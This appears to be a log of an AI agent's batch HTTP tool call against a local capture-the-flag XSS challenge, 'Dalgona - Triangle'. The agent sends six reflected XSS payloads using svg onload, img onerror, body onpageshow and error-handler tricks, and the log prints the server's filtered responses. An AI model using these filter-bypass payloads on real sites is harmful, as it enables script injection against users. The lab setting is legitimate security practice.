# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: try_error_handler_xss
- **Call ID**: 3ETGjppeuxdXg3qIDNs8AlQ2LRX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 8192
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=window.onerror=function(e){alert('XSS')};throw%20'XSS'%3E
    /page?name=%22%3E%3Csvg/onload=window.addEventListener('error',function(){alert('XSS')});throw%20'XSS'%3E
    /page?name=%22%3E%3Csvg/onload=try{null[0]}catch(e){alert('XSS')}%3E
    /page?name=%22%3E%3Csvg/onload=Promise.reject('XSS').catch(alert)%3E
    /page?name=%22%3E%3Cimg/src=x/onerror=alert('XSS')%3E
    /page?name=%22%3E%3Cbody/onpageshow=alert('XSS')%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [3/6] /page?name=%22%3E%3Csvg/onload=try{null[0]}catch(e){alert('XSS')}%3E -> Status: 200, Size: 1042 bytes
[info] [5/6] /page?name=%22%3E%3Cimg/src=x/onerror=alert('XSS')%3E -> Status: 200, Size: 1027 bytes
[info] [4/6] /page?name=%22%3E%3Csvg/onload=Promise.reject('XSS').catch(alert)%3E -> Status: 200, Size: 1042 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=window.addEventListener('error',function(){alert('XSS')});throw%20'XSS'%3E -> Status: 200, Size: 972 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=window.onerror=function(e){alert('XSS')};throw%20'XSS'%3E -> Status: 200, Size: 955 bytes
[info] [6/6] /page?name=%22%3E%3Cbody/onpageshow=alert('XSS')%3E -> Status: 200, Size: 925 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'XSS' in response
[info] Request #5: Found keyword 'XSS' in response
[info] Request #4: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2882051412.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #3 ---
Path: /page?name=%22%3E%3Csvg/onload=try{null[0]}catch(e){alert('XSS')}%3E
Status: 200
Size: 1042 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:25 GMT
Content-Length: 1042


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=try{null[0]}catch(e){alert()}>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=try{null[0]}catch(e){alert()}>">
  24 |                 </form>
  25 |             </div>


--- Request #5 ---
Path: /page?name=%22%3E%3Cimg/src=x/onerror=alert('XSS')%3E
Status: 200
Size: 1027 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:25 GMT
Content-Length: 1027


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">mg/src=x/onerror=alert()>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">mg/src=x/onerror=alert()>">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Csvg/onload=Promise.reject('XSS').catch(alert)%3E
Status: 200
Size: 1042 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:27 GMT
Content-Length: 1042


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Promise.reject().catch(alert)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=Promise.reject().catch(alert)>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=window.addEventListener('error',function(){alert('XSS')});throw%20'XSS'%3E
Status: 200
Size: 972 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:28 GMT
Content-Length: 972


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.addEventListener('error',function(){alert()});throw >">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=window.onerror=function(e){alert('XSS')};throw%20'XSS'%3E
Status: 200
Size: 955 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:28 GMT
Content-Length: 955


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window.onerror=function(e){alert()};throw >">
                </form>
            </div>
        </div>
    </html>


--- Request #6 ---
Path: /page?name=%22%3E%3Cbody/onpageshow=alert('XSS')%3E
Status: 200
Size: 925 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:41:28 GMT
Content-Length: 925


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ody/onpageshow=alert()>">
                </form>
            </div>
        </div>
    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 3      /page?name=%22%3E%3Csvg/onload=try{null[0]}ca...   200      1042      
[info] 5      /page?name=%22%3E%3Cimg/src=x/onerror=alert('...   200      1027      
[info] 4      /page?name=%22%3E%3Csvg/onload=Promise.reject...   200      1042      
[info] 2      /page?name=%22%3E%3Csvg/onload=window.addEven...   200      972       
[info] 1      /page?name=%22%3E%3Csvg/onload=window.onerror...   200      955       
[info] 6      /page?name=%22%3E%3Cbody/onpageshow=alert('XS...   200      925       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
